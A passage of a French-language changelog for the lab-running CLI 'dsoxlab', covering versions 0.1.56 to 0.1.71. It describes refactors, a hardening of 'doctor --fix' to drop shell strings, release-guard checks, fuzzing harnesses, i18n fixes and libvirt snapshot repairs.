  `shell` déclare son `workdir`, un lab `vm` ses `targets` et ses deux
  playbooks.

  **Le test généré échoue**, il n'est pas sauté. Un squelette vert d'emblée
  apprendrait la mauvaise habitude, celle de noter sans rien vérifier ; et un
  test sauté ne dit ni que le travail reste à faire, ni qu'il est fait. Un test
  rouge dit la première chose, qui est celle dont son auteur a besoin.

  Le squelette produit est éprouvé contre les **schémas publiés**, et pas
  seulement contre `validate-structure` : le contrat est gelé et ses schémas
  sont publiés, donc les ignorer laisserait le générateur diverger vers une
  variante sans que rien ne le dise. Ce contrôle a attrapé la première version
  de ce générateur, qui écrivait un `:` non quoté dans une description — du YAML
  d'apparence valide qui ne se chargeait pas, et un lab qui disparaissait en
  silence.

## [0.1.70] - 2026-08-24

### Modifié

- **`doctor --fix` ne joue plus de chaînes shell : un correctif typé et
  catégorisé.** (#89) La commande la plus intrusive de l'outil, souvent sous
  sudo, était aussi la seule à exécuter des chaînes interprétées par un shell
  (`subprocess.run(..., shell=True)`, l'unique occurrence de `src/dsoxlab/`).
  Les remédiations sont désormais un `Fix` typé : une séquence d'argv jouée
  **dans l'ordre, token par token, sans aucun shell**, par le wrapper central
  `run_command`. Un argument qui porte une espace arrive entier à la commande,
  exactement ce qu'une chaîne shell aurait redécoupé ; un nouveau test le
  prouve.

  Chaque correctif porte aussi une catégorie, et c'est elle qui pilote le
  message : `automatic` (exécuté, effet immédiat), `manual` (**jamais**
  exécuté : `--fix` nomme le geste, l'humain le pose), `needs_relogin` et
  `needs_reboot` (exécutés, puis `doctor` dit que la ligne restera rouge
  jusqu'à la reconnexion ou au redémarrage : un effet différé, pas un échec).
  Avant cela, un `usermod -aG` réussi ressemblait trait pour trait à un
  `usermod` raté : l'utilisateur relançait `doctor`, revoyait le même rouge,
  et concluait que le correctif avait échoué.

  `doctor --json` expose désormais `fix_kind` sur chaque contrôle, et `fix`
  devient la forme lisible des commandes typées (documenté dans
  `docs/machine-output.fr.md`).

### Corrigé

- **Rien ne disait qu'une version fusionnée n'avait jamais été taguée.** C'est
  arrivé deux fois le 2026-08-24 : la 0.1.64, puis la 0.1.68, ont été fusionnées
  sur main, décrites au CHANGELOG, et jamais taguées. PyPI restait une version
  en arrière pendant que le dépôt avançait. Les contrôles existants demandent
  tous si le tag *suivant* peut être posé ; aucun ne demandait si le précédent
  l'avait été. Une version enjambée ne se rattrape pas : la suivante prend sa
  place, et ce que la première annonçait ne part jamais chez personne.

  `check-release.py` vérifie désormais que **toute version décrite au CHANGELOG
  est servie par l'index PyPI**, hormis celle qu'on s'apprête à publier. Il
  interroge l'index plutôt que les tags git, parce que c'est la question qui
  compte : la 0.1.26 est installable alors qu'aucun tag ne la porte, ayant été
  publiée sous celui de la 0.1.25. Cette exemption est nommée et motivée dans le
  script, comme l'est déjà la liste des chemins absents de `generer-doc.py`.

  Un second test est né du premier : retirer un contrôle de la séquence de
  `main()` ne faisait rougir aucun test, puisqu'ils appellent tous les fonctions
  directement. Un contrôle qui existe mais que personne n'appelle ne garde rien
  — un test vérifie maintenant que les huit sont réellement câblés.


## [0.1.69] - 2026-08-24

### Modifié

- **`cli.py` devient un paquet, découpé par public** (issue #119). Il était
  passé de point d'entrée à fourre-tout : **3 289 lignes** et 34 commandes,
  alors que la logique métier vit ailleurs. Pas un défaut de conception mais de
  trajectoire, chaque commande nouvelle y ajoutant ses options, sa validation et
  son orchestration. `catalog`, `infra` et `status`, livrés le même jour, le
  rendaient difficile à repousser encore.

  Quatorze modules désormais, aucun au-dessus de 400 lignes sauf un (voir plus
  bas) : `contexte`, `parcours`, `indices`, `progression` pour l'apprenant ;
  `infrastructure`, `destruction`, `etat` ; `catalogues` ; `auteur`,
  `instructeur`, `diagnostic` ; plus `_socle`, `_commun` et `_barres` pour ce
  qu'ils partagent.

  **Rien ne bouge pour qui est dehors.** `dsoxlab.cli:main` reste le point
  d'entrée déclaré et `from dsoxlab.cli import app` fonctionne toujours. Surtout,
  `dsoxlab --help` liste les mêmes commandes **dans le même ordre** : Typer les
  affiche dans leur ordre d'enregistrement, donc le découpage les réordonnait en
  silence. Cet ordre est maintenant une décision explicite et testée, plutôt
  qu'une conséquence de l'endroit où quelqu'un a collé un décorateur.

  Le découpage a par ailleurs montré que trois helpers de barres de progression,
  utilisés par `provision` et `run`, s'étaient retrouvés collés après `destroy`,
  ce qui expliquait ses 435 lignes. Ils ont désormais leur module.

  `_commun.py` est lui-même scindé en trois, selon le moment où chaque helper
  intervient : la résolution du contexte d'une commande reste dans `_commun`,
  `_amorcage` porte ce qui encadre toute invocation (le callback global, la
  version, l'avis de mise à jour), et `_validation` porte le verdict. Fichier le
  plus gros : **380 lignes**.

  Deux choses sont apparues en découpant. Trois helpers de barres de
  progression, utilisés par `provision` et `run`, s'étaient retrouvés collés
  après `destroy`, ce qui expliquait ses 435 lignes ; ils ont désormais leur
  module. Et deux patchs de `test_contrat_honore.py` étaient **inertes** : ils
  posaient l'attribut sur le paquet quand `progression.submit` appelle sa propre
  liaison, si bien que ces tests jouaient sur le vrai 0/100 et non sur les
  40/100 qu'ils annoncent. L'adresse est corrigée et documentée ; les deux
  passent toujours, donc rien ne se cachait derrière.

## [0.1.68] - 2026-08-24

### Ajouté

- **`dsoxlab status` répond à « où en suis-je ? »** (issue #80). L'état d'un lab
  existait, mais éparpillé : le contexte actif dans un JSON, la note dans une
  base SQLite, le répertoire de travail sur le disque, les conteneurs chez
  Docker. Chaque commande en reconstituait un morceau à sa façon, donc aucune ne
  pouvait répondre. Un seul service le calcule désormais, et cinq états le
  nomment :

  | `state` | Ce qu'il veut dire |
  | --- | --- |
  | `not_started` | rien n'est préparé |
  | `ready` | environnement prêt, rien n'y a été touché |
  | `in_progress` | le travail a commencé |
  | `validated` | une note a été obtenue |
  | `degraded` | un service déclaré ne tourne plus |

  **`ready` et `in_progress` se distinguent par le travail lui-même**, et non
  par le fait d'avoir joué `run` : celui-ci retient une empreinte du répertoire
  de travail, et l'état la compare. Ajouter un fichier, en modifier un, en vider
  un, tout compte. Sur un lab `vm`, le travail se fait sur la machine, où aucune
  empreinte locale ne le verrait, et le `detail` le dit plutôt que de laisser
  croire à une mesure qui n'a pas eu lieu.

  `degraded` prime sur tout, parce que c'est le seul état qui appelle un geste
  immédiat. Un service jamais démarré n'est **pas** une dégradation : c'est le
  cas normal avant le premier `run`, et les confondre ferait virer au rouge tout
  lab à service.

### Modifié

- **`dsoxlab status` ne vérifie plus la connectivité SSH ; `dsoxlab infra
  status` s'en charge.** Le nom qui devait porter « où en suis-je ? » était pris
  par une commande d'infrastructure, sans rien à dire sur un catalogue sans bloc
  `infra:`. Lancé sans lab actif, `status` nomme désormais la nouvelle commande,
  pour que personne ne cherche un comportement qui a déménagé.


### Corrigé

- **Le garde-fou de publication donnait son feu vert quand il ne pouvait pas
  mesurer.** La publication de la 0.1.67 l'a montré : `gh` a été injoignable un
  instant, le contrôle de CI s'est dégradé en note — qui n'empêche rien — et le
  script a conclu « Tout est bon » alors que la CI tournait encore. Ne pas
  savoir si la CI est verte appelle la même décision que savoir qu'elle ne l'est
  pas : ne pas taguer, PyPI étant définitif. Un état de CI illisible vaut
  désormais une **attente** (sortie 2), comme une CI encore en cours.

  `--ci-verifiee` existe pour le cas où `gh` est absent ou muet : il transforme
  cette attente en note assumée, pour que l'affirmation soit celle d'un humain
  et qu'elle se voie. Il ne peut pas couvrir une CI qui a répondu rouge.

  Deux découvertes en corrigeant : `check=False` ne couvre que le code de
  retour, donc un `gh` absent du `PATH` levait `FileNotFoundError` et détruisait
  tout le rapport, y compris les sept contrôles qui avaient répondu. Et le
  script n'avait toujours aucun test là-dessus ; il en a cinq de plus.


## [0.1.67] - 2026-08-24

### Ajouté

- **`dsoxlab catalog` : installer un catalogue, et l'utiliser depuis n'importe
  où** (issue #78). Séparer le moteur des catalogues est une bonne décision
  d'architecture, mais elle était entièrement à la charge de l'utilisateur :
  rien ne disait quels catalogues existent, comment en installer un, ni qu'il
  fallait lancer dsoxlab depuis l'intérieur du répertoire cloné. Cinq
  sous-commandes comblent l'écart :

  ```console
  $ dsoxlab catalog list              # les connus, et ceux qui sont installés
  $ dsoxlab catalog add linux         # le cloner, et le rendre actif
  $ cd ~ && dsoxlab list-labs         # marche, sans se placer dedans
  $ dsoxlab catalog use ansible       # changer l'actif
  $ dsoxlab catalog update [<id>]     # en mettre un à jour, ou tous
  $ dsoxlab catalog remove <id>       # en retirer un
  ```

  **Le répertoire courant reste prioritaire.** Le catalogue actif n'est consulté
  qu'**après** la remontée depuis le répertoire de travail, jamais avant : qui
  se place dans un catalogue cloné à la main s'attend à travailler dessus.
  L'inverse ferait qu'un `catalog add` changerait silencieusement ce que fait un
  `dsoxlab check` lancé dans un dépôt existant : un effet de bord muet, à
  distance, et sur la commande qui note le travail.

  Le registre des catalogues connus est un **manifeste packagé avec l'outil**
  (`templates/catalogues.yml`), pas un service distant : un registre est un
  composant à héberger, surveiller et maintenir disponible, pour un projet qui
  compte aujourd'hui trois catalogues. Un manifeste versionné a de plus un
  mérite qu'un service n'a pas — il est révisable en pull request : proposer un
  catalogue tiers devient une contribution ordinaire. N'importe quelle URL git
  est acceptée aussi, y compris absente du manifeste : le manifeste facilite la
  découverte, il ne restreint rien.

  Le moteur reste neutre vis-à-vis des domaines, et un test l'impose :
  `services/catalog.py` ne contient aucun nom de domaine, seulement des
  identifiants et des URL venus du manifeste ou de la ligne de commande.

### Corrigé

- **Un nom de fonction de test pouvait faire échouer le commit pour fuite de
  secret.** Le hook `trufflehog` tourne avec `--results=verified`, ce qui est la
  bonne exigence : il ne bloque que sur un secret vérifié. Mais son détecteur
  *Lob* reconnaît les clés de test de ce service à leur seul préfixe `test_`, et
  une clé Lob de test est vérifiée **sans appel réseau**. Mesuré contre la
  commande exacte du hook : un nom de **quarante caractères précisément** le
  déclenche, 39 et 41 non.

  Sept noms de tests du dépôt portaient déjà cette forme. Aucun n'avait jamais
  rien déclenché, le hook ne lisant que le diff : ils attendaient le premier
  contributeur qui toucherait à leur fichier. Ils sont renommés, et un test
  refuse désormais cette longueur dans `tests/`, `tests_e2e/` et `fuzz/`, pour
  que le défaut se dise là, en une seconde et avec sa raison, plutôt qu'au
  `pre-push` sous les traits d'une fuite de secret.

  **Le détecteur n'a pas été exclu.** Retirer Lob aurait réglé le symptôme en
  retirant une capacité de détection, pour un service que le projet n'utilise pas
  aujourd'hui mais dont rien ne dit qu'il ne l'utilisera jamais. Renommer coûte
  un mot et n'enlève rien au scan.


- **Le garde-fou de publication n'était pas fiable, de deux façons, toutes deux
  constatées en publiant les 0.1.65 et 0.1.66.** Il garde une publication qui ne
  se défait pas, donc s'y tromper coûte plus cher qu'ailleurs. Rien ne change
  dans la roue publiée : `scripts/` est de l'outillage de développement, d'où
  l'absence de bump de version.

  - *Il comptait les fichiers non suivis comme un arbre sale.* Ce dépôt porte en
    permanence des nœuds `/dev/null` à sa racine (`.bashrc`, `.gitconfig`,
    `.idea`, `.mcp.json`…), que `git status --porcelain` liste en non suivis. Le
    contrôle passait donc ou échouait selon que ces montages étaient visibles à
    cet instant, c'est-à-dire par intermittence, dans l'outil même qui garde une
    publication définitive. Or un garde-fou qui se déclenche au hasard finit
    contourné. Seules les modifications de fichiers **suivis** bloquent
    désormais un tag ; les non suivis sont nommés dans un avertissement, parce
    qu'un `git add` oublié est un vrai risque qu'aucun script ne peut trancher à
    la place de qui écrit le code.
  - *`--publiee <tag>` ignorait le tag qu'on lui donnait* et interrogeait PyPI
    sur la version empaquetée du moment. Une fois la version suivante fusionnée,
    `--publiee v0.1.65` annonçait « la version 0.1.66 est absente de PyPI » :
    un verdict faux, sur une version pourtant bien livrée.

  Le script n'avait aucun test. Il en a cinq, chacun rouge sans sa correction.

## [0.1.66] - 2026-08-24

### Corrigé

- **Un conteneur arrêté était rapporté comme une commande d'initialisation en
  échec.** Quand `post_start` tombait sur un conteneur qui ne tournait plus,
  Docker répondait `container <64 caractères hexadécimaux> is not running`, et
  dsoxlab reprenait cette phrase dans « l'initialisation du service « x » a
  échoué sur « y » ». Deux erreurs à la fois : cela envoyait chercher un défaut
  dans une commande qui n'avait jamais été jouée, et cela désignait le conteneur
  par un identifiant que personne n'avait jamais vu. Le message dit maintenant
  que le conteneur s'est arrêté, donne son **code de sortie** et les **dix
  dernières lignes de ses logs**, et nomme le conteneur tel qu'il a été déclaré.
  Le contrôle n'a lieu qu'après l'échec d'un `docker exec` : un service sain
  n'est jamais interrogé pour rien.

- **Le contrôle de documentation était rouge chez le contributeur et vert en
  intégration continue.** Il lisait tous les Markdown de la racine, y compris
  ceux que git ne suit pas. Un `CLAUDE.md` citant `~/.config/dsoxlab/config.yaml`
  pour dire que ce chemin n'existe pas encore suffisait à faire échouer deux
  tests en local, là où l'intégration continue, qui n'a pas ce fichier, restait
  verte. Le contrôle ne retient plus que les fichiers versionnés, et retombe sur
  tout ce qu'il trouve s'il n'y a pas de dépôt git, pour qu'une archive extraite
  ne rende pas le contrôle vert en le vidant.

### Modifié

- **Les deux tests d'intégration Docker de `services` déclarent enfin la sonde
  `ready_exec` que le contrat recommande** (issue #155). Ils enchaînaient un
  `docker exec` juste après `start()` sans que rien n'ait prouvé que le
  conteneur pouvait en recevoir un : l'attente implicite tenait à la charge de
  la machine. Leurs messages d'échec portent aussi l'état du conteneur, son code
  de sortie et ses logs : un échec intermittent en intégration continue ne
  laisse aucune autre trace, et un `assert x.ok` nu ne laissait rien à
  diagnostiquer.
## [0.1.65] - 2026-08-24

### Ajouté

- **`--json` couvre désormais toutes les commandes dont la sortie a une
  structure.** `show`, `scores`, `next`, `doctor` et `validate-structure`
  rejoignent `list-labs`, `progress`, `check`, `status` et `support` : dix
  commandes, un document chacune, toutes passant par `machine.emit()` et
  portant donc `schema`. Une intégration ne pouvait lire qu'un quart de ce que
  l'outil sait ; pour le reste, elle devait analyser des tableaux Rich dont la
  largeur dépend du terminal.

- **Un verdict se lit sans le traduire.** `doctor` donne à chaque contrôle une
  `key` stable (`kvm`, `pytest`, `libvirt_pool`…) et un `state` en jeton (`ok`,
  `failed`, `choice_required`) ; `validate-structure` donne à chaque anomalie la
  `key` de la règle qui a parlé, ses `params`, et un `kind` qui nomme la
  famille. Le libellé traduit est posé à côté, pour l'affichage seulement. La
  conception paresseuse aurait recopié la phrase affichée dans un champ :
  d'apparence complète, et inutilisable, puisque aucun consommateur ne peut
  distinguer le vert du rouge sans analyser du français ou de l'anglais. Un test
  joue `doctor --json` dans les deux langues et exige des clés et des états
  identiques là où les libellés diffèrent.

- **[Une page de documentation pour la sortie machine](docs/machine-output.fr.md)
  ([EN](docs/machine-output.md))** : chaque document champ par champ, les codes
  de retour, et la règle d'évolution. Un champ ajouté laisse `schema` où il
  est ; un champ qui change de sens l'incrémente. Le texte traduit et la sortie
  brute de pytest sont explicitement hors du contrat ; les jetons stables et les
  codes de retour y sont. Le `fullhelp` a gagné la section correspondante, dans
  les deux langues.

### Corrigé

- **Un diagnostic qui plantait en diagnostiquant.** `virsh version` et
  `incus list` sont joués avec un délai de cinq secondes, et la `TimeoutExpired`
  n'était pas rattrapée : sur un hôte dont la socket libvirt ne répond jamais,
  elle emportait toute la commande `doctor`. Depuis que `doctor --json` est une
  interface, elle emportait avec elle le document de l'appelant et lui rendait
  une trace Python. Une sonde qui ne répond pas est désormais rapportée comme un
  composant qui ne répond pas, avec le geste qui le corrige.

### Modifié

- `doctor --json --fix` est refusé, et dit pourquoi : les commandes de
  remédiation écrivent sur la sortie standard, et le document sortirait précédé
  de la sortie d'apt. On lit le diagnostic d'abord, on agit ensuite.

- `Check` porte son identité (`key`) et en dérive son libellé, au lieu de les
  écrire tous les deux à chaque appel, où rien n'empêchait qu'ils divergent. Son
  `status_key` devient un `state`, pour que le mot affiché au terminal et le
  jeton rendu à un programme viennent de la même source.

Closes #83.

## [0.1.64] - 2026-08-24

### Corrigé

- **Un output Terraform mal formé faisait planter la construction de
  l'inventaire.** `{"hosts": {"value": "10.99.0.11"}}` suffisait : le code
  prenait la valeur pour un objet et appelait `.items()` dessus, ce qui rendait
  un `AttributeError` au moment de jouer un lab, sans jamais dire que la cause
  était un state Terraform périmé. Ce document fait trente-quatre octets et
  personne ne l'avait écrit à la main : c'est le nouveau harnais de fuzzing qui
  l'a trouvé, en moins de trente mille exécutions.

### Ajouté

- **Le fuzzing couvre désormais toutes les entrées que le moteur ne produit pas
  lui-même.** Deux harnais s'ajoutent aux deux existants, et chacun assère un
  contrat différent, parce que chaque entrée est non fiable pour une raison
  différente :

  - **`.dsoxlab-context.json`** vit sur le disque de l'apprenant : édité à la
    main par curiosité, tronqué par un portable refermé au mauvais moment,
    laissé par une version ancienne. Son harnais n'a **aucune exception de
    contrat**, et c'est tout son propos : `read_context` promet de rendre un
    contexte vide plutôt que de lever, parce que perdre le contexte coûte un
    `dsoxlab use` alors qu'une exception coûte la CLI entière.
  - **Les outputs Terraform** viennent d'un binaire externe dont la version,
    les providers et le schéma de sortie bougent sans que dsoxlab le sache. Le
    harnais vise ce que `build_inventory` **fait** du document, et non le
    `json.loads` qui le précède : celui-là est déjà protégé, et le fuzzer n'y
    mesurerait que la bibliothèque standard.

  Le commentaire du job de CI énumère les entrées couvertes et dit, pour
  chacune, pourquoi elle n'est pas fiable.

## [0.1.63] - 2026-08-24

- **La documentation décrivait un produit qui n'existe pas.** Trois
  affirmations de la section « Persistence » des deux README étaient fausses, et
  c'étaient celles que suit un lecteur cherchant ses notes : une base
  `~/.local/share/dsoxlab/progress.db`, un fichier de configuration utilisateur
  `~/.config/dsoxlab/config.yaml`, et `XDG_DATA_HOME` / `XDG_CONFIG_HOME` pour
  les déplacer. La base est `<catalogue>/.dsoxlab.db`, une par catalogue, et
  aucun fichier de configuration n'est lu nulle part. Quatre autres
  affirmations ont suivi le même chemin : une progression « conforme à la
  spécification XDG », `incus` et `kvm` présentés comme des runtimes (il y en a
  deux, `shell` et `vm`, et le backend est le choix du catalogue), une carte
  d'architecture nommant des classes `IncusRuntime` et `KvmRuntime` qui
  n'existent pas, et un champ `runtime.host` dans l'exemple de `lab.yaml` le
  plus en vue, qu'aucun code ne lit.

- L'aide de `--lab-home` annonçait « racine du dépôt linux-training », nommant
  un catalogue comme s'il était le seul, dans les deux langues. Elle dit
  désormais « le catalogue de labs ».

### Ajouté

- **Un contrôle qui interdit à la dérive de recommencer.** Les emplacements de
  fichiers documentés sont désormais confrontés au code comme l'était déjà la
  table des commandes : `scripts/generer-doc.py` relève les emplacements réels
  **en appelant les fonctions que la CLI appelle**, sur un `HOME` jetable, puis
  signale tout chemin qu'une page cite et qui ne correspond à aucun d'eux.
  Prouvé par mutation, et par six tests dans
  `tests/test_documentation_synchrone.py`. Un chemin peut être cité pour dire
  qu'il **n'**existe **pas**, mais par la seule page dont c'est le sujet, et un
  test vérifie qu'il est bien absent du code.

### Modifié

- **Documentation découpée par public**, chaque page nommant son lecteur dès ses
  premières lignes : [l'apprenant](docs/learner.fr.md), [l'auteur de
  catalogue](docs/catalog-author.fr.md), [le formateur](docs/trainer.fr.md),
  plus deux références communes aux trois ([où dsoxlab écrit](docs/files.fr.md)
  et [les commandes](docs/commands.fr.md), toujours produites par la CLI). Les
  deux README gardent leur rôle de porte d'entrée et se lisent maintenant en
  trente secondes. Aucun générateur de site n'est introduit : cette décision
  appartient au propriétaire du dépôt.

- `Documentation` dans `pyproject.toml` pointe sur la documentation de l'outil
  plutôt que sur l'index générique d'un blog. La carte de l'architecture a
  déménagé dans `CONTRIBUTING.fr.md`, corrigée, là où les contributeurs à qui
  elle s'adresse la trouveront.

Closes #86.

## [0.1.62] - 2026-08-24

### Corrigé

- **Le premier `Tab` d'une session ne proposait rien**, le second fonctionnait.
  zsh charge le fichier `#compdef` à la première tabulation et attend qu'il
  produise les propositions **de cette invocation-là** ; le script que typer
  génère se contente de définir la fonction, puis de l'enregistrer pour la
  suite. Un `Tab` muet se lit comme « la complétion ne marche pas », et personne
  ne rappuie une seconde fois pour vérifier une fonctionnalité qu'il croit
  absente : le coût est un abandon silencieux, pas une gêne. Le script installé
  appelle désormais sa fonction après l'avoir enregistrée, et la raison de cette
  divergence avec l'amont est écrite **dans le fichier posé**, pour que personne
  ne la retire un jour sans savoir pourquoi elle existe. Reproduit et vérifié
  dans un zsh réel sous pseudo-terminal, avant et après : un appel direct au
  mécanisme de complétion ne traverse pas la couche en cause.

### Ajouté

- **`dsoxlab completion install` et `dsoxlab completion show`.** Le premier
  installe l'auto-complétion, le second imprime le script sans rien écrire, pour
  qui veut le poser lui-même.

### Déprécié

- **`dsoxlab install` est déprécié, et sera retiré en 0.3.0.** C'était le premier
  nom de commande que voyait un utilisateur dans l'aide, et il promettait
  d'installer l'outil, déjà installé. Il continue de faire ce que fait
  `completion install`, en le signalant.

  Il **n'écrit plus de wrapper** dans `~/.local/bin`. Deux défauts vécus tenaient
  à ce fichier : un chemin contenant une espace cassait le `exec` faute de
  quoting, et surtout `write_text()` sur un lien symbolique écrit dans **la
  cible**, donc le binaire réel d'`uv` était remplacé par un script pointant sur
  lui-même. `uv tool install` et `pipx` posent déjà leur lanceur exactement là :
  le remplacer ne faisait que défaire ce que leur prochaine mise à jour
  remettrait.

## [0.1.61] - 2026-08-24

### Ajouté

- **Les schémas publiés sont désormais éprouvés sur des documents, pas seulement
  sur des noms de clés.** Le contrôle existant compare, par analyse syntaxique
  de `models/`, les clés que le parseur lit aux `properties` du schéma : il
  attrape une clé oubliée ou inventée, et rien de ce qui se trouve à
  l'intérieur. Un `type` faux, un `enum` incomplet, un `pattern` trop lâche ou
  une borne à côté passaient donc sans un mot. Ces défauts-là ne dérangent
  jamais dsoxlab, qui ne lit pas ses propres schémas : ils dérangent l'auteur de
  catalogue, dans son éditeur et dans sa CI. Un schéma faux fait autorité à
  tort, ce qui est la position la moins confortable possible.

  Le contrôle va maintenant dans les deux sens. Le catalogue de démonstration
  packagé, celui que `dsoxlab demo` dépose, est validé fichier par fichier ; et
  seize documents fautifs, **une faute chacun**, doivent être refusés, à
  l'endroit exact de la faute. Chaque cas part du document valide, ce qui rend
  la preuve solide : si la base passe et que la variante échoue, c'est bien la
  faute qui a été refusée, et pas autre chose.

### Interne

- `jsonschema` entre en dépendance de **développement**, jamais de runtime : le
  moteur a son propre parseur et n'a pas à valider par le schéma à l'exécution.

## [0.1.60] - 2026-08-24

### Corrigé

- **Un catalogue mal formé parlait français sous `DSOXLAB_LANG=en`.** Chaque
  message affiché par `validate-structure` venait d'un champ `message` écrit à
  la main dans une dataclass de validator, qu'aucun garde-fou ne pouvait voir :
  les quatre puits que surveille le garde-fou i18n (`help=`, les helpers
  d'affichage, `raise`, les verbes de sortie de Rich) ne couvrent pas une valeur
  rangée dans une dataclass. `ContentIssue`, `MetadataIssue` et `StructureIssue`
  portent désormais une **clé** et ses paramètres, exactement comme
  `ContractIssue` le faisait déjà, et c'est la CLI qui compose la phrase. 39
  clés ajoutées en anglais et en français. `check_doc_url()` suit la même
  règle : il rend une `ContentIssue` au lieu d'un motif qu'il rédigeait.

- **Les erreurs de contrat du `meta.yml` étaient françaises elles aussi**, et
  celles-là atteignent l'écran : `discovery/repo.py` les laisse remonter et
  `cli.py` les affiche. Elles sont levées en `ContractError`, qui porte
  `source`, `field`, une clé i18n et ses paramètres, le patron que
  `UnsupportedSchemaVersion` et `ProviderUnresolved` suivaient déjà. Le modèle
  reste agnostique de la langue ; la CLI dit la phrase et l'encadre du chemin
  du fichier.

- **Un champ mal typé du `meta.yml` rendait un traceback brut sur
  `list-labs`**, parce que le scanner relit ce fichier pour l'ordre des
  sections et que rien n'attrapait l'erreur sur ce chemin, là où les autres
  commandes passaient par `_read_repo` et obtenaient une phrase. Les deux
  chemins passent désormais par le même helper.

### Changé

- Les 24 `ValueError` de `models/` ont été triées sur une seule question : ce
  message atteint-il un humain qui lit l'interface ? 17 oui, par le `meta.yml`,
  et suivent le patron. 7 non : elles viennent d'un `lab.yaml`, dont le seul
  lecteur est `discovery/scanner.py`, qui écarte le lab et journalise la
  raison. Celles-là lèvent une `LabYamlError` dont le texte reste technique,
  parce que traduire ce qui ne s'affiche jamais est du travail perdu et du
  bruit dans les tables de traduction.

- Le garde-fou i18n couvre désormais `models/`, dont l'exclusion en bloc
  disparaît, et gagne un cinquième puits pour les anomalies que
  `validate-structure` affiche. Il connaît `LabYamlError` par son nom, ce qui
  rend le tri **vérifiable** : le jour où l'un de ces messages doit s'afficher,
  il change de classe et le garde-fou réclame sa clé.

Closes #139.

## [0.1.59] - 2026-08-23

### Modifié

- **La description du projet disait ce que l'outil fait pour son auteur.**
  « Un framework CLI neutre vis-à-vis du domaine qui pilote des labs répartis
  dans plusieurs dépôts » était juste quand elle a été écrite. Ce qui a changé
  depuis n'est pas une fonctionnalité, c'est la nature de l'outil : le contrat
  déclaratif, les runtimes interchangeables, la validation et les diagnostics en
  font un moteur que quelqu'un d'autre peut employer pour ses propres exercices.
  Les quatre emplacements (`pyproject.toml`, la description GitHub, les deux
  README et `fullhelp`) portent désormais la même phrase : dsoxlab transforme des
  exercices déclaratifs en environnements **reproductibles, exécutables et
  vérifiables**.

- **`fullhelp` annonçait des runtimes qui n'existent plus.** Il promettait un
  « conteneur incus ou VM KVM » là où le contrat n'expose que deux types,
  `shell` et `vm` : Incus est un backend de `vm`, choisi par le `meta.yml` du
  catalogue, pas un runtime que l'apprenant déclare. Il liait aussi chaque lab à
  un guide d'un site précis, et énumérait des niveaux (`l1`, `lfcs`, `rhcsa`)
  qui appartiennent à un catalogue particulier, alors que c'est le catalogue qui
  nomme ses sections et ses niveaux.

## [0.1.58] - 2026-08-23

### Corrigé

- **`doctor` affichait « 0 lab » sans dire pourquoi.** `list-labs` explique très
  bien, lui : il nomme le fichier, la version en cause et la commande qui
  répare. `doctor` se contentait d'un rouge muet, alors que c'est lui qu'on
  lance quand quelque chose cloche, et lui qu'on colle dans un rapport de bug.
  Le contrôle compare désormais les `lab.yaml` **présents sur le disque** aux
  labs réellement chargés, et nomme l'écart. Cet écart couvre d'un coup les
  trois façons dont un lab devient invisible, sans avoir à deviner laquelle
  s'applique : un `schema_version` trop récent, un fichier qui lève au parsing,
  ou un lab déclaré au `meta.yml` mais absent du disque.

- **Un `lab.yaml` qui lève au parsing n'allait qu'au journal**, que rien
  n'affiche : il disparaissait sans laisser de trace exploitable, ce dont le
  `CLAUDE.md` fait son piège n°4. `CatalogScan` retient désormais le chemin et
  la raison.

### Interne

- La règle de recherche des `lab.yaml` est extraite dans le scanner et exposée
  par `compter_fichiers_labs()`. Un premier jet la dupliquait dans `doctor`, et
  les deux définitions divergeaient dès l'écriture : le comptage ignorait les
  `tp-*/` que le scanner accepte pour les anciens dépôts.

## [0.1.57] - 2026-08-23

### Corrigé

- **Un exécutable absent rendait une trace Python.** La CLI convertit
  soigneusement `CommandError`, `DomainNotFound`, `UnsupportedSchemaVersion` et
  les erreurs du contrat en message traduit suivi d'un code de sortie ;
  `FileNotFoundError`, lui, traversait tout et remontait à l'interpréteur. Or
  une trace dit « l'outil est cassé » alors qu'il manque le plus souvent un
  binaire que l'apprenant peut poser lui-même. Le filet est posé dans
  `_I18nGroup.invoke`, au même endroit que celui du Ctrl-C : c'est le seul point
  qui couvre les vingt-quatre commandes sans en instrumenter aucune. Un nom sans
  séparateur a été cherché dans le `PATH`, donc c'est un exécutable et le code
  rendu est **127**, celui que le shell emploie pour « command not found » ; un
  chemin désigne un fichier et rend **2**.

### Changé

- **`click` n'est plus une dépendance déclarée.** Son dernier importeur a
  disparu en 0.1.50 avec la migration de la complétion vers `autocompletion=`,
  et typer 0.27 ne dépend plus de click : il le vendore. La dépendance était
  donc installée pour rien. Vérifié après retrait : `click` disparaît
  complètement de `uv.lock`, les 544 tests et les 16 tests de bout en bout
  passent, et la roue installée pilote toujours les trois catalogues.

## [0.1.56] - 2026-08-21

### Corrigé

- **Les snapshots ne fonctionnaient sur aucune VM dsoxlab, et l'échec était
  muet.** Le template Terraform packagé démarre ses machines en UEFI — les
  images cloud modernes n'embarquent plus de bootloader BIOS — et libvirt refuse
  les snapshots **internes** sur un firmware pflash : `internal snapshots of a
  VM with pflash based firmware are not supported`. C'est exactement ce que
  demandait `infra/snapshot/kvm.py`. Il prend désormais un snapshot **externe**
  (`--disk-only --atomic`), vérifié sur un domaine UEFI réel.

- **Le chemin du fichier de recouvrement est passé, plus deviné.** Sur un disque
  `type='volume'` — la forme que produit le template — libvirt refuse de le
  déduire lui-même (`cannot generate external snapshot name for disk 'vda'
  without source`), donc un snapshot externe naïf échouait tout autant que
  l'interne. `create` passe maintenant un `--diskspec` par disque inscriptible.
  Le cdrom cloud-init en est exclu : lui en donner un ferait échouer tout le
  snapshot.

- **`run` échoue désormais quand un point de reprise exigé ne peut pas être
  pris.** C'est le changement qui compte le plus. `runtimes/vm.py` avalait
  l'échec dans un `logger.warning`, et aucun `logging.basicConfig` n'existe dans
  ce paquet : un lab qui déclare `snapshot_required: true` démarrait **sans le
  filet qu'il réclame**, `run` sortait en 0, et l'apprenant l'apprenait au
  moment d'en avoir besoin. C'est ce silence qui a laissé la fonctionnalité
  cassée sans que personne ne le voie. Un lab qui se passe de filet déclare
  toujours `snapshot_required: false`, qui est le défaut et ce que déclarent
  aujourd'hui tous les labs de tous les catalogues.

- **Le retour arrière est une autre opération, et il est écrit comme telle.**
  libvirt refuse `snapshot-revert` sur un snapshot externe (`Invalid target
  domain state 'disk-snapshot'`). `revert` arrête désormais la machine, vide le
  fichier de recouvrement par l'API de stockage de libvirt et la redémarre : le
  chemin du disque ne change pas, donc le XML du domaine n'est jamais réécrit et
  le point de reprise reste utilisable. Il refuse d'agir quand le point de
  reprise n'est plus la couche du dessus, plutôt que de jeter le mauvais fichier.

